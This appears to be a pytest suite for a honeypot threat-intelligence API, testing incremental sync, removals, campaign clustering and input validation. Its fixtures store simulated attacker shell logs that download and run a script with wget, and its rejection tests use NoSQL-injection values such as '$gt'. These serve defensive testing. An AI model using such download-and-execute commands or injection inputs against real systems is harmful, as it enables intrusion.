import base64
import json
import os
import random
import subprocess
import sys
from datetime import datetime, timedelta, timezone

import pytest

import api
import api_tokens
import campaigns
import changes
import rule_engine
import threatIntel
import trusted_ips
from conftest import REPO

IPS = [f"198.51.100.{n}" for n in range(1, 13)]


def iso(dt):
    return rule_engine._format_utc_iso(dt)


def utcnow():
    return datetime.now(timezone.utc)


@pytest.fixture
def get(db, client):
    headers = {"Authorization": f"Bearer {api_tokens.create(db, 'tool', None, utcnow())}"}

    def call(path, status=200, **params):
        response = client.get(f"/api/v1/{path}", query_string=params, headers=headers)
        assert response.status_code == status, response.get_json()
        return response.get_json()
    return call


@pytest.fixture
def geo(monkeypatch):
    monkeypatch.setattr(threatIntel, "batch_geolocate", lambda ips: ({}, []))


class Tool:
    def __init__(self, get, name="threats", limit=3, **filters):
        self.get, self.name, self.filters, self.limit = get, name, filters, limit
        self.key = "ip" if name == "threats" else "id"
        self.since, self.copy = None, {}

    def sync(self, between_pages=lambda: None):
        params = {**self.filters, "limit": self.limit, **({"updated_since": self.since} if self.since else {})}
        rows, removed, cursor = [], [], None
        while True:
            page = self.get(self.name, **params, **({"cursor": cursor} if cursor else {}))
            assert len(page[self.name]) + len(page["removed"]) <= self.limit
            rows += page[self.name]
            removed += page["removed"]
            cursor = page["next_cursor"]
            assert (cursor is None) or page["next_updated_since"] is None
            if not cursor:
                break
            between_pages()
        keys = [row[self.key] for row in rows + removed]
        assert len(keys) == len(set(keys))
        self.copy.update({row[self.key]: row for row in rows})
        for row in removed:
            self.copy.pop(row[self.key], None)
        self.since = page["next_updated_since"]
        return sorted(row[self.key] for row in rows), sorted(row[self.key] for row in removed)


def alert(db, ip, rule="MLS001", score=40, at=None, name=None):
    at = at or utcnow()
    db["alerts"].insert_one({"_id": f"{ip}-{rule}-{name or iso(at)}", "ip": ip, "rule_id": rule, "rule_name": rule,
                             "severity": "high", "score": score, "status": "new", "tags": ["ssh", "brute"],
                             "mitre": ["T1110"], "sensor_id": "sensor-1", "created_at": iso(at)})


def score(db):
    return threatIntel.recompute_threats(db)


def campaign(db, cid, members):
    now = iso(utcnow())
    with changes.batch(db) as at:
        db["campaigns"].insert_one({"_id": cid, "name": f"Campaign {cid}", "members": members, "size": len(members),
                                    "cohesion": {"level": "high"}, "created_at": now, "last_seen": now,
                                    "sensors": ["sensor-1"], "updated_at": at})


def test_nothing_new_returns_nothing(db, get):
    for ip in IPS:
        alert(db, ip)
        alert(db, ip, "MLS002")
    score(db)
    tool = Tool(get)
    assert tool.sync() == (sorted(IPS), [])
    before = list(db["threats"].find())
    for _ in range(3):
        score(db)
        assert tool.sync() == ([], [])
    assert list(db["threats"].find()) == before


def test_a_new_alert_only_returns_its_attacker(db, get):
    for ip in IPS:
        alert(db, ip)
    score(db)
    tool = Tool(get)
    tool.sync()
    alert(db, IPS[4])
    score(db)
    assert tool.sync() == ([IPS[4]], [])
    assert tool.sync() == ([], [])


def test_score_change_without_new_activity(db, get):
    old = utcnow() - timedelta(days=3)
    alert(db, IPS[0], score=80, at=old)
    alert(db, IPS[1], score=60, at=old)
    alert(db, IPS[2], score=60, at=old)
    score(db)
    tool = Tool(get)
    tool.sync()
    before = tool.copy[IPS[1]]
    campaign(db, 1, IPS[:2])
    score(db)
    assert tool.sync() == (IPS[:2], [])
    after = tool.copy[IPS[1]]
    assert (before["verdict"], after["verdict"], after["last_seen"]) == ("suspicious", "malicious", before["last_seen"])
    assert after["updated_at"] > before["updated_at"]


def test_internal_fields_do_not_count_as_a_change(db, get):
    for ip in IPS[:3]:
        alert(db, ip, score=80)
    campaign(db, 1, IPS[:2])
    score(db)
    tool = Tool(get)
    tool.sync()
    db["campaigns"].update_one({"_id": 1}, {"$set": {"members": IPS[:3], "size": 3}})
    score(db)
    assert tool.sync() == ([IPS[2]], [])
    assert db["threats"].find_one({"ip": IPS[0]})["campaign"]["size"] == 3


def test_removed_attackers(db, get):
    for ip in IPS[:6]:
        alert(db, ip)
    score(db)
    tool, late = Tool(get), Tool(get)
    tool.sync()
    db["alerts"].delete_many({"ip": {"$in": IPS[:2]}})
    score(db)
    trusted_ips.add(db, trusted_ips.parse_entry(IPS[2]))
    trusted_ips.enforce(db)
    assert tool.sync() == ([], sorted(IPS[:3]))
    assert tool.sync() == ([], [])
    assert late.sync() == (sorted(IPS[3:6]), [])

    alert(db, IPS[0])
    score(db)
    assert tool.sync() == ([IPS[0]], [])
    assert db["removed_threats"].count_documents({}) == 2


def test_every_attacker_removed(db, get):
    alert(db, IPS[0])
    score(db)
    tool = Tool(get)
    tool.sync()
    db["alerts"].delete_many({})
    assert score(db) == 0
    assert tool.sync() == ([], [IPS[0]])


def test_filters_report_what_no_longer_matches(db, get):
    alert(db, IPS[0], score=90, name="a")
    alert(db, IPS[1], score=90, name="a")
    alert(db, IPS[2], score=20, name="a")
    score(db)
    tools = [Tool(get, verdict="malicious"), Tool(get, min_score=70), Tool(get, min_score=70, verdict="malicious")]
    for tool in tools:
        assert tool.sync() == (IPS[:2], [])
    db["alerts"].update_one({"ip": IPS[0]}, {"$set": {"score": 10}})
    alert(db, IPS[2], "MLS002", score=90)
    score(db)
    for tool in tools:
        assert tool.sync() == ([IPS[2]], [IPS[0]])
        assert sorted(tool.copy) == IPS[1:3]
    assert get("threats", min_score=0)["total"] == 3
    assert get("threats", min_score=100)["total"] <= 1


def test_changes_between_two_pages(db, get):
    for index, ip in enumerate(IPS):
        alert(db, ip, score=index * 5, name="a")
    score(db)
    tool = Tool(get, limit=2)
    rng = random.Random(1)

    def shuffle_scores():
        for ip in IPS:
            db["alerts"].update_one({"ip": ip}, {"$set": {"score": rng.randrange(100)}})
        score(db)

    assert tool.sync(shuffle_scores) == (sorted(IPS), [])
    tool.sync()
    assert tool.copy == {row["ip"]: row for row in get("threats")["threats"]}


def test_a_write_in_progress_is_never_missed(db, get):
    for ip in IPS[:4]:
        alert(db, ip)
    score(db)
    tool = Tool(get)
    tool.sync()
    with changes.batch(db) as slow:
        with changes.batch(db) as fast:
            db["threats"].update_one({"ip": IPS[1]}, {"$set": {"protocol-score": 77, "updated_at": fast}})
        assert fast > slow
        assert tool.sync() == ([IPS[1]], [])
        assert tool.sync() == ([IPS[1]], [])
        db["threats"].update_one({"ip": IPS[0]}, {"$set": {"protocol-score": 99, "updated_at": slow}})
    assert tool.sync() == (IPS[:2], [])
    assert tool.sync() == ([], [])


def test_interrupted_writer_is_forgotten(db, get):
    alert(db, IPS[0])
    score(db)
    meta = db["meta"].find_one({"_id": "changes"})
    crashed = lambda age: db["meta"].update_one(
        {"_id": "changes"}, {"$set": {"writers": [{"id": "x", "at": iso(utcnow() - age)}]}})
    crashed(timedelta(minutes=10))
    assert changes.window(db)[1] is None
    crashed(timedelta(hours=2))
    assert changes.window(db)[1] == meta["last"]
    with changes.batch(db):
        assert len(db["meta"].find_one({"_id": "changes"})["writers"]) == 1
    with pytest.raises(RuntimeError):
        with changes.batch(db):
            raise RuntimeError
    assert db["meta"].find_one({"_id": "changes"})["writers"] == []


def test_interrupted_removal_is_cancelled(db, get):
    at = utcnow() - timedelta(hours=1)
    for ip in IPS[:3]:
        alert(db, ip)
        attack(db, ip, "45.33.32.1", at)
    for _ in range(2):
        campaigns.rebuild_campaigns(db)
        score(db)
    tools = [Tool(get), Tool(get, "campaigns")]
    for tool in tools:
        tool.sync()
    with changes.batch(db) as at:
        changes.mark_removed(db, "threats", [IPS[0]], at)
        changes.mark_removed(db, "campaigns", [1], at)
    campaigns.rebuild_campaigns(db)
    score(db)
    assert [tool.sync() for tool in tools] == [([IPS[0]], []), ([1], [])]
    assert [tool.sync() for tool in tools] == [([], []), ([], [])]


def test_dates_always_move_forward(db):
    future = iso(utcnow() + timedelta(days=1))
    with changes.batch(db):
        pass
    db["meta"].update_one({"_id": "changes"}, {"$set": {"last": future}})
    seen = [future]
    for _ in range(3):
        with changes.batch(db) as at:
            seen.append(at)
    assert seen == sorted(set(seen))


@pytest.mark.parametrize("seed", range(4))
def test_random_activity(db, get, seed):
    rng = random.Random(seed)
    tools = [Tool(get, limit=rng.randint(1, 5)), Tool(get, limit=4, min_score=50), Tool(get, "campaigns", limit=2)]
    ids = iter(range(1, 1000))

    def step():
        action = rng.randrange(7)
        ip = rng.choice(IPS)
        if action <= 1:
            alert(db, ip, f"MLS00{rng.randrange(4)}", rng.randrange(5, 90), name=str(rng.random()))
        elif action == 2:
            db["alerts"].delete_many({"ip": ip})
        elif action == 3:
            campaign(db, next(ids), rng.sample(IPS, 3))
        elif action == 4:
            db["alerts"].update_many({"ip": ip}, {"$set": {"score": rng.randrange(5, 90)}})
        elif action == 5:
            trusted_ips.add(db, trusted_ips.parse_entry(ip))
            trusted_ips.enforce(db)
        else:
            trusted_ips.remove(db, trusted_ips.parse_entry(ip))
        if rng.random() < 0.7:
            score(db)

    for _ in range(12):
        for _ in range(rng.randint(0, 3)):
            step()
        for tool in tools:
            tool.sync(step)
    score(db)
    for tool in tools:
        tool.sync()
        fresh = Tool(get, tool.name, 100, **tool.filters)
        fresh.sync()
        assert tool.copy == fresh.copy
        assert tool.sync() == ([], [])


TOOLS = ["alpha", "bravo", "carbon", "delta", "ember", "falcon", "gamma"]


def attack(db, ip, script, at):
    tool = TOOLS[int(script.rsplit(".", 1)[1]) % len(TOOLS)]
    commands = [f"mkdir /tmp/{tool}", f"wget http://{script}/{tool}.sh", f"chmod +x {tool}.sh", f"./{tool}.sh --{tool}"]
    db["logs"].insert_many([{"_id": f"{ip}-{script}-{iso(at)}-{index}", "ip": ip, "protocol": "ssh", "action": command,
                             "kind": "command", "user": "root", "sensor_id": "sensor-1",
                             "timestamp": iso(at + timedelta(seconds=index))} for index, command in enumerate(commands)])


def test_campaigns_only_move_when_they_change(db, get):
    at = utcnow() - timedelta(hours=1)
    for index, ip in enumerate(IPS[:6]):
        attack(db, ip, "45.33.32.156" if index < 3 else "45.33.32.157", at)
    campaigns.rebuild_campaigns(db)
    tool = Tool(get, "campaigns")
    assert tool.sync() == ([1, 2], [])
    before = {doc["_id"]: doc for doc in db["campaigns"].find()}
    campaigns.rebuild_campaigns(db)
    assert tool.sync() == ([], [])
    assert {doc["_id"]: doc for doc in db["campaigns"].find()} == before

    db["logs"].insert_one({"_id": "noise", "ip": "192.0.2.200", "protocol": "http", "action": "GET", "path": "/x",
                           "sensor_id": "sensor-1", "timestamp": iso(at)})
    campaigns.rebuild_campaigns(db)
    assert tool.sync() == ([], [])

    attack(db, IPS[6], "45.33.32.157", at)
    campaigns.rebuild_campaigns(db)
    assert tool.sync() == ([2], [])
    assert tool.copy[2]["size"] == 4


def test_campaign_moves_when_its_scores_change(db, get, geo):
    alert(db, IPS[0], score=40, name="a")
    alert(db, IPS[1], score=30, name="a")
    campaign(db, 1, IPS[:2])
    score(db)
    tool = Tool(get, "campaigns")
    tool.sync()
    db["alerts"].update_one({"ip": IPS[1]}, {"$set": {"score": 65}})
    score(db)
    assert tool.sync() == ([1], [])
    assert tool.copy[1]["max_score"] == 65
    score(db)
    assert tool.sync() == ([], [])
    assert "scores_key" not in get("campaigns/1")


def test_merged_and_removed_campaigns(db, get):
    at = utcnow() - timedelta(hours=1)
    for index, ip in enumerate(IPS[:9]):
        attack(db, ip, f"45.33.32.{index // 3}", at)
    campaigns.rebuild_campaigns(db)
    tool = Tool(get, "campaigns")
    assert tool.sync() == ([1, 2, 3], [])
    attack(db, IPS[0], "45.33.32.1", at + timedelta(minutes=1))
    db["logs"].delete_many({"ip": {"$in": IPS[6:9]}})
    campaigns.rebuild_campaigns(db)
    page = get("campaigns", updated_since=tool.since)
    kept = page["campaigns"][0]["id"]
    assert {row["id"]: row["merged_into"] for row in page["removed"]} == {3 - kept: kept, 3: None}
    trusted_ips.add(db, trusted_ips.parse_entry("198.51.100.0/24"))
    trusted_ips.enforce(db)
    tool.sync()
    assert tool.copy == {}


def test_more_than_500_campaigns(db, get):
    with changes.batch(db) as at:
        db["campaigns"].insert_many([{"_id": cid, "name": f"C{cid}", "members": [], "size": 2, "updated_at": at}
                                     for cid in range(1, 1202)])
    page = get("campaigns")
    assert (len(page["campaigns"]), page["total"]) == (500, 1201)
    tool = Tool(get, "campaigns", limit=500)
    assert tool.sync() == (list(range(1, 1202)), [])
    assert tool.sync() == ([], [])


def test_upgrade_from_an_older_version(db, get):
    alert(db, IPS[0])
    db["threats"].insert_many([{"ip": IPS[0], "protocol-score": 1, "log_count": 4}, {"ip": IPS[1], "protocol-score": 1}])
    db["campaigns"].insert_one({"_id": 4, "name": "Old", "members": IPS[:2], "updated_at": iso(utcnow())})
    page = get("threats")
    assert (len(page["threats"]), page["next_updated_since"]) == (2, None)
    get("threats", 410, updated_since=iso(utcnow() - timedelta(minutes=1)))
    score(db)
    campaigns.rebuild_campaigns(db)
    tool = Tool(get)
    assert tool.sync() == ([IPS[0]], [])
    assert tool.sync() == ([], [])
    assert "log_count" not in db["threats"].find_one({"ip": IPS[0]})


def test_old_removals_are_forgotten(db, get):
    for ip in IPS[:3]:
        alert(db, ip)
    score(db)
    first = Tool(get)
    first.sync()
    db["alerts"].delete_many({"ip": IPS[0]})
    score(db)
    second = Tool(get)
    second.sync()
    changes.forget_removed(db, utcnow())
    assert first.sync() == ([], [IPS[0]])
    first.since = first.since and iso(datetime.fromisoformat(second.since) - timedelta(seconds=30))
    changes.forget_removed(db, utcnow() + changes.KEEP_REMOVED + timedelta(minutes=1))
    assert db["removed_threats"].count_documents({}) == 0
    assert second.sync() == ([], [])
    assert "read everything again" in get("threats", 410, updated_since=first.since)["error"]


@pytest.mark.parametrize("value", ["2026-13-01", "yesterday", "", "1767225600", "2026-01-01T00:00:00+99:00", "$gt",
                                   "0001-01-01T00:00:00+14:00", "2" * 5000, "\ud7ff", "9999-12-31T23:59:59-14:00",
                                   "2999-01-01"])
def test_refused_dates(db, get, value):
    score(db)
    assert "updated_since" in get("threats", 400, updated_since=value)["error"]


def test_accepted_dates(db, client):
    headers = {"Authorization": f"Bearer {api_tokens.create(db, 'tool', None, utcnow())}"}
    db["meta"].insert_one({"_id": "changes", "since": "2026-01-01T00:00:00.000000Z", "last": "2026-06-01T10:00:00.000000Z",
                           "writers": []})
    db["threats"].insert_one({"ip": IPS[0], "updated_at": "2026-06-01T10:00:00.000000Z"})
    for value, count in (("2026-06-01", 1), ("2026-06-01T12:00:00%2B02:00", 0), ("2026-06-01T11:59:59%2B02:00", 1),
                         ("2026-06-01T11:59:59+02:00", 1), ("2026-06-01T10:00:00Z", 0), ("2026-06-01T09:59:59", 1),
                         ("2026-06-01T09:59:59.999999Z", 1)):
        response = client.get(f"/api/v1/threats?updated_since={value}", headers=headers)
        assert (response.status_code, len(response.get_json().get("threats", []))) == (200, count), value


def encoded(value):
    return base64.urlsafe_b64encode(json.dumps(value).encode()).decode()


def test_refused_cursors(db, get):
    for ip in IPS[:3]:
        alert(db, ip)
    score(db)
    cursor = get("threats", limit=1)["next_cursor"]
    after, synced, key = json.loads(base64.urlsafe_b64decode(cursor))
    for bad in ("", "x", "é", "[]", encoded([]), encoded({"$gt": ""}), encoded([{"$gt": ""}, synced, key]),
                encoded([None, synced, key]), encoded([1, synced, key]), encoded([after, {"$ne": 1}, key]),
                encoded([after, "2026", key]), encoded(["\ud800", synced, key]), encoded([after, synced, key, 1]),
                base64.urlsafe_b64encode(b"[" * 380).decode(), "A" * 100000):
        assert "Invalid cursor" in get("threats", 400, cursor=bad)["error"], bad
    for number in (-1, 1 << 63, 1.5, True, "1"):
        get("campaigns", 400, cursor=encoded([number, synced, key]))
    for params in ({"min_score": 1}, {"verdict": "benign"}, {"sensor_id": "x"}, {"updated_since": synced}):
        assert "another request" in get("threats", 400, cursor=cursor, **params)["error"]
    assert len(get("threats", cursor=cursor, limit=2)["threats"]) == 2


@pytest.mark.parametrize("params", [{"min_score": "101"}, {"min_score": "-1"}, {"min_score": "x"}, {"skip": "1"},
                                    {"range": "24h", "updated_since": "2026-01-01"}])
def test_refused_filters(db, get, params):
    get("threats", 400, **params)


def test_trusted_name_is_not_shown_through_a_campaign(db, get):
    alert(db, IPS[0])
    campaign(db, 1, IPS[:2])
    db["campaigns"].update_one({"_id": 1}, {"$set": {"name": "Shell dropper · 203.0.113.9"}})
    score(db)
    assert get("threats")["threats"][0]["campaign"]["name"].endswith("203.0.113.9")
    trusted_ips.add(db, trusted_ips.parse_entry("203.0.113.9"))
    assert "203.0.113.9" not in json.dumps([get("threats"), get("campaigns"), get(f"attackers/{IPS[0]}")])


def test_clustering_gives_the_same_result_in_every_process(db):
    at = utcnow() - timedelta(hours=2)
    rng = random.Random(3)
    for index, ip in enumerate(f"198.51.{n // 200}.{n % 200 + 1}" for n in range(60)):
        attack(db, ip, f"45.33.32.{index % 7}", at + timedelta(minutes=rng.randrange(60)))
        for extra in range(4):
            db["logs"].insert_one({"_id": f"{ip}-{extra}", "ip": ip, "protocol": rng.choice(["http", "ftp", "telnet"]),
                                   "action": "Login failed", "user": rng.choice("abcdef"), "path": rng.choice("xyz"),
                                   "sensor_id": "sensor-1", "timestamp": iso(at + timedelta(seconds=extra))})
    scripts = str(REPO / "manager" / "scripts")
    results = []
    for seed in "123":
        run = subprocess.run([sys.executable, "-B", f"{scripts}/campaigns.py"], capture_output=True, text=True,
                             env={**os.environ, "PYTHONHASHSEED": seed})
        assert run.returncode == 0, run.stdout + run.stderr
        results.append([(doc["_id"], doc["updated_at"]) for doc in db["campaigns"].find().sort("_id", 1)])
    assert results[0] and results[0] == results[1] == results[2]
